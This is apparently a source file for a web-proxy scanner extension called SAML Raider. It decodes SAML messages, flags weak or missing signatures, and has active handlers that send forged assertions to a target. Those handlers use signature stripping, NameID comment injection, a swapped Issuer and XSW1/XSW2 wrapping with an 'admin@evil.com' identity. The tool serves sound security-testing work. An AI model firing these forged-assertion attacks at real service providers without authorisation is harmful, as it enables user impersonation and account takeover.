// SAML Raider — SAML assertion detection, decoding, and active signature testing
// Passive: Detects SAMLResponse/SAMLRequest, checks for weak signatures, missing time constraints.
// Active: Signature stripping, comment injection, XSW attacks, SAML decoding.

registerExtenderCallbacks({
    extensionName: "SAML Raider",
    extensionDescription: "Detects SAML assertions, decodes them, and actively tests for signature bypass and XML signature wrapping",
    extensionVersion: "2.0.0",
    extensionAuthor: "Pry"
});

function getHeader(headers, name) {
    if (!headers) return null;
    var keys = Object.keys(headers);
    var lower = name.toLowerCase();
    for (var i = 0; i < keys.length; i++) {
        if (keys[i].toLowerCase() === lower) {
            return headers[keys[i]];
        }
    }
    return null;
}

function extractParam(data, paramName) {
    if (!data) return null;
    var parts = data.split("&");
    for (var i = 0; i < parts.length; i++) {
        var eqIdx = parts[i].indexOf("=");
        if (eqIdx !== -1) {
            var key = parts[i].substring(0, eqIdx);
            if (key === paramName) {
                var value = parts[i].substring(eqIdx + 1);
                try {
                    return helpers.urlDecode(value);
                } catch (e) {
                    return value;
                }
            }
        }
    }
    return null;
}

function tryBase64Decode(str) {
    if (!str) return null;
    try {
        return helpers.base64Decode(str);
    } catch (e) {
        return null;
    }
}

function analyzeSAML(decoded, paramName, url) {
    var issues = [];

    if (!decoded || decoded.length < 10) return issues;

    var isSAML = decoded.indexOf("saml") !== -1 ||
        decoded.indexOf("SAML") !== -1 ||
        decoded.indexOf("Assertion") !== -1 ||
        decoded.indexOf("urn:oasis:names:tc:SAML") !== -1;

    if (!isSAML) return issues;

    var hasSignature = decoded.indexOf("SignatureValue") !== -1 ||
        decoded.indexOf("ds:Signature") !== -1 ||
        decoded.indexOf("DigestValue") !== -1;

    if (!hasSignature) {
        issues.push({
            name: "SAML Assertion Without Signature",
            detail: "SAML " + paramName + " at " + url + " does not contain a digital signature. " +
                "Unsigned SAML assertions can be forged by attackers to impersonate any user.",
            severity: "high",
            confidence: "firm",
            remediation: "Ensure all SAML assertions are digitally signed and that the service provider validates signatures.",
            url: url
        });
    }

    var assertionCount = 0;
    var searchStr = decoded;
    var idx = searchStr.indexOf("<saml:Assertion");
    while (idx !== -1) {
        assertionCount++;
        searchStr = searchStr.substring(idx + 16);
        idx = searchStr.indexOf("<saml:Assertion");
    }
    searchStr = decoded;
    idx = searchStr.indexOf("<Assertion");
    while (idx !== -1) {
        assertionCount++;
        searchStr = searchStr.substring(idx + 10);
        idx = searchStr.indexOf("<Assertion");
    }

    if (assertionCount > 1) {
        issues.push({
            name: "Potential SAML XML Signature Wrapping",
            detail: "Multiple SAML Assertion elements (" + assertionCount + ") detected in " + paramName + " at " + url + ". " +
                "This may indicate an XML Signature Wrapping (XSW) attack where a forged assertion is injected alongside the signed one.",
            severity: "medium",
            confidence: "tentative",
            remediation: "Implement strict XML schema validation and ensure only one Assertion element is processed.",
            url: url
        });
    }

    var weakSigAlgs = [
        { pattern: "rsa-sha1", name: "RSA-SHA1" },
        { pattern: "dsa-sha1", name: "DSA-SHA1" },
        { pattern: "sha1", name: "SHA1" }
    ];
    for (var s = 0; s < weakSigAlgs.length; s++) {
        if (decoded.toLowerCase().indexOf(weakSigAlgs[s].pattern) !== -1) {
            issues.push({
                name: "SAML Weak Signature Algorithm: " + weakSigAlgs[s].name,
                detail: "SAML assertion uses weak signature algorithm " + weakSigAlgs[s].name + " in " + paramName + " at " + url + ". " +
                    "SHA-1 based algorithms are considered cryptographically weak.",
                severity: "medium",
                confidence: "firm",
                remediation: "Use SHA-256 or stronger signature algorithms for SAML assertions.",
                url: url
            });
            break;
        }
    }

    var hasConditions = decoded.indexOf("Conditions") !== -1;
    var hasNotBefore = decoded.indexOf("NotBefore") !== -1;
    var hasNotOnOrAfter = decoded.indexOf("NotOnOrAfter") !== -1;

    if (hasConditions && (!hasNotBefore || !hasNotOnOrAfter)) {
        issues.push({
            name: "SAML Assertion Missing Time Constraints",
            detail: "SAML assertion in " + paramName + " at " + url + " has Conditions element but is missing " +
                (!hasNotBefore ? "NotBefore" : "") + (!hasNotOnOrAfter ? " NotOnOrAfter" : "") +
                " attribute(s). This may allow replay attacks.",
            severity: "medium",
            confidence: "tentative",
            remediation: "Include both NotBefore and NotOnOrAfter in SAML Conditions to prevent replay attacks.",
            url: url
        });
    }

    var issuerMatch = /<(?:saml:)?Issuer[^>]*>([^<]+)<\//.exec(decoded);
    var nameIDMatch = /<(?:saml:)?NameID[^>]*>([^<]+)<\//.exec(decoded);
    var destMatch = /Destination="([^"]+)"/.exec(decoded);

    if (issues.length === 0 || issuerMatch || nameIDMatch) {
        var detail = "SAML " + paramName + " detected at " + url + ".";
        if (issuerMatch) detail += " Issuer: " + issuerMatch[1] + ".";
        if (nameIDMatch) detail += " NameID: " + nameIDMatch[1] + ".";
        if (destMatch) detail += " Destination: " + destMatch[1] + ".";
        if (hasSignature) detail += " Signature present.";

        issues.push({
            name: "SAML Assertion Detected",
            detail: detail,
            severity: "info",
            confidence: "certain",
            remediation: "Review SAML implementation for adherence to SAML 2.0 security best practices.",
            url: url
        });
    }

    return issues;
}

callbacks.addScannerCheck({
    passiveAuditRequest: function(req, resp) {
        if (!req || !req.url) return [];

        var url = req.url;
        var issues = [];

        var qIdx = url.indexOf("?");
        var queryStr = qIdx !== -1 ? url.substring(qIdx + 1) : "";
        var body = req.body || "";

        var sources = [queryStr, body];
        var samlParams = ["SAMLResponse", "SAMLRequest"];

        for (var s = 0; s < sources.length; s++) {
            for (var p = 0; p < samlParams.length; p++) {
                var value = extractParam(sources[s], samlParams[p]);
                if (value) {
                    var decoded = tryBase64Decode(value);
                    if (decoded) {
                        var samlIssues = analyzeSAML(decoded, samlParams[p], url);
                        for (var si = 0; si < samlIssues.length; si++) {
                            issues.push(samlIssues[si]);
                        }
                    }
                }
            }
        }

        if (resp && resp.body) {
            var respBody = resp.body;
            if (respBody.indexOf("SAMLResponse") !== -1 || respBody.indexOf("SAMLRequest") !== -1) {
                var samlValuePattern = /(?:SAMLResponse|SAMLRequest)[^a-zA-Z0-9]*(?:value="|>)([a-zA-Z0-9+\/=]+)/g;
                samlValuePattern.lastIndex = 0;
                var match;
                while ((match = samlValuePattern.exec(respBody)) !== null) {
                    var decoded2 = tryBase64Decode(match[1]);
                    if (decoded2) {
                        var respIssues = analyzeSAML(decoded2, "SAMLResponse (in response body)", url);
                        for (var ri = 0; ri < respIssues.length; ri++) {
                            issues.push(respIssues[ri]);
                        }
                    }
                }
            }
        }

        if (issues.length > 0) {
            callbacks.printOutput("[SAML Raider] Found " + issues.length + " SAML finding(s) at " + url);
        }
        return issues;
    }
});

// ========== ACTIVE CONTEXT MENU HANDLERS ==========

// Helper: Extract SAML from request
function extractSAMLFromRequest(targetURL, requestData) {
    var body = (requestData && requestData.body) ? requestData.body : "";
    var qIdx = targetURL.indexOf("?");
    var queryStr = qIdx !== -1 ? targetURL.substring(qIdx + 1) : "";

    var sources = [body, queryStr];
    var samlParams = ["SAMLResponse", "SAMLRequest"];

    for (var s = 0; s < sources.length; s++) {
        for (var p = 0; p < samlParams.length; p++) {
            var value = extractParam(sources[s], samlParams[p]);
            if (value) {
                return { paramName: samlParams[p], encoded: value, source: s === 0 ? "body" : "query" };
            }
        }
    }
    return null;
}

callbacks.addContextMenuItem("Test SAML Signature Bypass", "test-signature");
callbacks.registerContextMenuHandler("test-signature", function(targetURL, requestData) {
    callbacks.printOutput("\n[SAML Raider] === Testing SAML Signature Bypass on " + targetURL + " ===");

    var method = (requestData && requestData.method) ? requestData.method : "POST";
    var headers = (requestData && requestData.headers) ? requestData.headers : {};
    var body = (requestData && requestData.body) ? requestData.body : "";

    var samlData = extractSAMLFromRequest(targetURL, requestData);
    if (!samlData) {
        callbacks.printOutput("[SAML Raider] Result: No SAMLResponse or SAMLRequest found in request.");
        return null;
    }

    var decoded = tryBase64Decode(samlData.encoded);
    if (!decoded) {
        callbacks.printOutput("[SAML Raider] Result: Could not base64-decode the SAML assertion.");
        return null;
    }

    callbacks.printOutput("[SAML Raider] Found " + samlData.paramName + " in " + samlData.source + " (" + decoded.length + " bytes)");
    var findings = 0;

    // Test 1: Signature stripping — remove ds:Signature blocks entirely
    var stripped = decoded.replace(/<ds:Signature[\s\S]*?<\/ds:Signature>/gi, "");
    stripped = stripped.replace(/<Signature[\s\S]*?<\/Signature>/gi, "");

    if (stripped !== decoded) {
        callbacks.printOutput("[SAML Raider] Testing: Signature stripping (removing ds:Signature blocks)...");
        var strippedEncoded = helpers.base64Encode(stripped);
        var strippedBody = body.replace(samlData.encoded, helpers.urlEncode(strippedEncoded));
        if (strippedBody === body) {
            strippedBody = body.replace(helpers.urlEncode(samlData.encoded), helpers.urlEncode(strippedEncoded));
        }

        var resp = helpers.makeHttpRequest(method, targetURL, headers, strippedBody);
        if (resp && resp.status) {
            callbacks.printOutput("[SAML Raider] Signature-stripped response: HTTP " + resp.status);
            if (resp.status >= 200 && resp.status < 400) {
                callbacks.printOutput("[SAML Raider] FINDING: Server accepted SAML assertion with signature REMOVED!");
                helpers.reportFinding(
                    "SAML Signature Bypass: Signature Stripping",
                    "critical",
                    "The service provider at " + targetURL + " accepted a SAML assertion after the " +
                    "ds:Signature element was completely removed (HTTP " + resp.status + "). " +
                    "An attacker can forge arbitrary SAML assertions to impersonate any user.",
                    targetURL
                );
                findings++;
            }
        }
    }

    // Test 2: Comment injection in NameID
    var nameIDMatch = /<(?:saml:)?NameID([^>]*)>([^<]+)<\//.exec(decoded);
    if (nameIDMatch) {
        var originalNameID = nameIDMatch[2];
        callbacks.printOutput("[SAML Raider] Testing: Comment injection in NameID (original: " + originalNameID + ")...");

        // Insert XML comment in middle of NameID
        var mid = Math.floor(originalNameID.length / 2);
        var injectedNameID = originalNameID.substring(0, mid) + "<!--injected-->" + originalNameID.substring(mid);
        var commentInjected = decoded.replace(originalNameID, injectedNameID);

        var commentEncoded = helpers.base64Encode(commentInjected);
        var commentBody = body.replace(samlData.encoded, helpers.urlEncode(commentEncoded));
        if (commentBody === body) {
            commentBody = body.replace(helpers.urlEncode(samlData.encoded), helpers.urlEncode(commentEncoded));
        }

        var commentResp = helpers.makeHttpRequest(method, targetURL, headers, commentBody);
        if (commentResp && commentResp.status) {
            callbacks.printOutput("[SAML Raider] Comment-injected response: HTTP " + commentResp.status);
            if (commentResp.status >= 200 && commentResp.status < 400) {
                callbacks.printOutput("[SAML Raider] FINDING: Server accepted SAML with XML comment injection in NameID!");
                helpers.reportFinding(
                    "SAML Comment Injection in NameID",
                    "high",
                    "The service provider at " + targetURL + " accepted a SAML assertion with an XML comment " +
                    "injected into the NameID ('" + injectedNameID + "'). This can be used to bypass signature " +
                    "validation while altering the authenticated identity.",
                    targetURL
                );
                findings++;
            }
        }
    }

    // Test 3: Modify assertion attributes without touching signature
    var issuerMatch2 = /<(?:saml:)?Issuer[^>]*>([^<]+)<\//.exec(decoded);
    if (issuerMatch2) {
        callbacks.printOutput("[SAML Raider] Testing: Issuer modification (original: " + issuerMatch2[1] + ")...");
        var modifiedDecoded = decoded.replace(issuerMatch2[1], "https://evil-idp.example.com");
        var modifiedEncoded = helpers.base64Encode(modifiedDecoded);
        var modifiedBody = body.replace(samlData.encoded, helpers.urlEncode(modifiedEncoded));
        if (modifiedBody === body) {
            modifiedBody = body.replace(helpers.urlEncode(samlData.encoded), helpers.urlEncode(modifiedEncoded));
        }

        var modResp = helpers.makeHttpRequest(method, targetURL, headers, modifiedBody);
        if (modResp && modResp.status) {
            callbacks.printOutput("[SAML Raider] Modified-issuer response: HTTP " + modResp.status);
            if (modResp.status >= 200 && modResp.status < 400) {
                callbacks.printOutput("[SAML Raider] FINDING: Server accepted SAML with modified Issuer (no signature check)!");
                helpers.reportFinding(
                    "SAML Signature Bypass: Modified Assertion Accepted",
                    "critical",
                    "The service provider at " + targetURL + " accepted a SAML assertion with a modified Issuer " +
                    "field (HTTP " + modResp.status + "). Signature validation is not properly enforced.",
                    targetURL
                );
                findings++;
            }
        }
    }

    if (findings === 0) {
        callbacks.printOutput("[SAML Raider] Result: No signature bypass detected. Server appears to validate signatures.");
    } else {
        callbacks.printOutput("[SAML Raider] Result: " + findings + " signature bypass(es) found.");
    }
    callbacks.printOutput("[SAML Raider] === Signature bypass test complete ===\n");
    return null;
});

callbacks.addContextMenuItem("Decode SAML Assertion", "decode-saml");
callbacks.registerContextMenuHandler("decode-saml", function(targetURL, requestData) {
    callbacks.printOutput("\n[SAML Raider] === Decoding SAML Assertion from " + targetURL + " ===");

    var samlData = extractSAMLFromRequest(targetURL, requestData);
    if (!samlData) {
        callbacks.printOutput("[SAML Raider] Result: No SAMLResponse or SAMLRequest found in request.");
        return null;
    }

    var decoded = tryBase64Decode(samlData.encoded);
    if (!decoded) {
        callbacks.printOutput("[SAML Raider] Result: Could not base64-decode the SAML data.");
        return null;
    }

    callbacks.printOutput("[SAML Raider] Parameter: " + samlData.paramName + " (" + samlData.source + ")");
    callbacks.printOutput("[SAML Raider] Decoded size: " + decoded.length + " bytes");
    callbacks.printOutput("[SAML Raider] --- BEGIN DECODED SAML ---");

    // Pretty-print by adding newlines before tags
    var formatted = decoded.replace(/></g, ">\n<");
    // Truncate for output sanity
    if (formatted.length > 5000) {
        callbacks.printOutput(formatted.substring(0, 5000));
        callbacks.printOutput("[SAML Raider] ... (truncated, " + formatted.length + " total chars)");
    } else {
        callbacks.printOutput(formatted);
    }
    callbacks.printOutput("[SAML Raider] --- END DECODED SAML ---");

    // Extract key fields
    var issuerMatch3 = /<(?:saml:)?Issuer[^>]*>([^<]+)<\//.exec(decoded);
    var nameIDMatch2 = /<(?:saml:)?NameID[^>]*>([^<]+)<\//.exec(decoded);
    var destMatch = /Destination="([^"]+)"/.exec(decoded);
    var audienceMatch = /<(?:saml:)?Audience[^>]*>([^<]+)<\//.exec(decoded);
    var hasSignature = decoded.indexOf("ds:Signature") !== -1 || decoded.indexOf("SignatureValue") !== -1;

    callbacks.printOutput("\n[SAML Raider] Summary:");
    if (issuerMatch3) callbacks.printOutput("  Issuer: " + issuerMatch3[1]);
    if (nameIDMatch2) callbacks.printOutput("  NameID: " + nameIDMatch2[1]);
    if (destMatch) callbacks.printOutput("  Destination: " + destMatch[1]);
    if (audienceMatch) callbacks.printOutput("  Audience: " + audienceMatch[1]);
    callbacks.printOutput("  Signature: " + (hasSignature ? "present" : "MISSING"));
    callbacks.printOutput("[SAML Raider] === Decode complete ===\n");
    return null;
});

callbacks.addContextMenuItem("Test XML Signature Wrapping", "test-xsw");
callbacks.registerContextMenuHandler("test-xsw", function(targetURL, requestData) {
    callbacks.printOutput("\n[SAML Raider] === Testing XML Signature Wrapping (XSW) on " + targetURL + " ===");

    var method = (requestData && requestData.method) ? requestData.method : "POST";
    var headers = (requestData && requestData.headers) ? requestData.headers : {};
    var body = (requestData && requestData.body) ? requestData.body : "";

    var samlData = extractSAMLFromRequest(targetURL, requestData);
    if (!samlData) {
        callbacks.printOutput("[SAML Raider] Result: No SAMLResponse or SAMLRequest found in request.");
        return null;
    }

    var decoded = tryBase64Decode(samlData.encoded);
    if (!decoded) {
        callbacks.printOutput("[SAML Raider] Result: Could not decode SAML assertion.");
        return null;
    }

    var hasSignature = decoded.indexOf("ds:Signature") !== -1 || decoded.indexOf("<Signature") !== -1;
    if (!hasSignature) {
        callbacks.printOutput("[SAML Raider] Result: No signature in assertion — XSW not applicable (try signature stripping instead).");
        return null;
    }

    var findings = 0;

    // XSW1: Duplicate the Response with a forged assertion before the signed one
    var nameIDMatch3 = /<(?:saml:)?NameID([^>]*)>([^<]+)<\//.exec(decoded);
    if (nameIDMatch3) {
        var originalNameID = nameIDMatch3[2];
        var evilNameID = "admin@evil.com";

        // XSW technique: clone the assertion with a different NameID, insert before the signed one
        var assertionMatch = /<(?:saml:)?Assertion[\s\S]*?<\/(?:saml:)?Assertion>/i.exec(decoded);
        if (assertionMatch) {
            var forgedAssertion = assertionMatch[0].replace(originalNameID, evilNameID);
            // Remove signature from forged assertion
            forgedAssertion = forgedAssertion.replace(/<ds:Signature[\s\S]*?<\/ds:Signature>/gi, "");
            forgedAssertion = forgedAssertion.replace(/<Signature[\s\S]*?<\/Signature>/gi, "");

            // XSW1: Insert forged assertion before the original
            var xsw1 = decoded.replace(assertionMatch[0], forgedAssertion + assertionMatch[0]);

            callbacks.printOutput("[SAML Raider] Testing XSW1: Forged assertion (NameID=" + evilNameID + ") inserted before signed assertion...");
            var xsw1Encoded = helpers.base64Encode(xsw1);
            var xsw1Body = body.replace(samlData.encoded, helpers.urlEncode(xsw1Encoded));
            if (xsw1Body === body) {
                xsw1Body = body.replace(helpers.urlEncode(samlData.encoded), helpers.urlEncode(xsw1Encoded));
            }

            var xsw1Resp = helpers.makeHttpRequest(method, targetURL, headers, xsw1Body);
            if (xsw1Resp && xsw1Resp.status) {
                callbacks.printOutput("[SAML Raider] XSW1 response: HTTP " + xsw1Resp.status);
                if (xsw1Resp.status >= 200 && xsw1Resp.status < 400) {
                    callbacks.printOutput("[SAML Raider] FINDING: Server accepted XSW1 — forged assertion may be processed!");
                    helpers.reportFinding(
                        "SAML XML Signature Wrapping (XSW1)",
                        "critical",
                        "The service provider at " + targetURL + " accepted a SAML response containing a forged " +
                        "unsigned assertion (NameID: " + evilNameID + ") alongside the original signed assertion " +
                        "(HTTP " + xsw1Resp.status + "). An attacker can impersonate any user by injecting a forged assertion.",
                        targetURL
                    );
                    findings++;
                }
            }

            // XSW2: Wrap the signed assertion inside the forged one
            var xsw2 = decoded.replace(assertionMatch[0],
                "<saml:Assertion xmlns:saml=\"urn:oasis:names:tc:SAML:2.0:assertion\">" +
                "<saml:NameID>" + evilNameID + "</saml:NameID>" +
                "<saml:Extensions>" + assertionMatch[0] + "</saml:Extensions>" +
                "</saml:Assertion>"
            );

            callbacks.printOutput("[SAML Raider] Testing XSW2: Signed assertion wrapped inside forged assertion...");
            var xsw2Encoded = helpers.base64Encode(xsw2);
            var xsw2Body = body.replace(samlData.encoded, helpers.urlEncode(xsw2Encoded));
            if (xsw2Body === body) {
                xsw2Body = body.replace(helpers.urlEncode(samlData.encoded), helpers.urlEncode(xsw2Encoded));
            }

            var xsw2Resp = helpers.makeHttpRequest(method, targetURL, headers, xsw2Body);
            if (xsw2Resp && xsw2Resp.status) {
                callbacks.printOutput("[SAML Raider] XSW2 response: HTTP " + xsw2Resp.status);
                if (xsw2Resp.status >= 200 && xsw2Resp.status < 400) {
                    callbacks.printOutput("[SAML Raider] FINDING: Server accepted XSW2 — wrapped assertion attack works!");
                    helpers.reportFinding(
                        "SAML XML Signature Wrapping (XSW2)",
                        "critical",
                        "The service provider at " + targetURL + " accepted a SAML response where the signed assertion " +
                        "was wrapped inside a forged outer assertion with NameID: " + evilNameID +
                        " (HTTP " + xsw2Resp.status + ").",
                        targetURL
                    );
                    findings++;
                }
            }
        }
    }

    if (findings === 0) {
        callbacks.printOutput("[SAML Raider] Result: No XSW vulnerabilities detected.");
    } else {
        callbacks.printOutput("[SAML Raider] Result: " + findings + " XSW attack(s) succeeded.");
    }
    callbacks.printOutput("[SAML Raider] === XSW test complete ===\n");
    return null;
});

callbacks.printOutput("[SAML Raider] Extension loaded — monitoring for SAML assertions and security weaknesses");
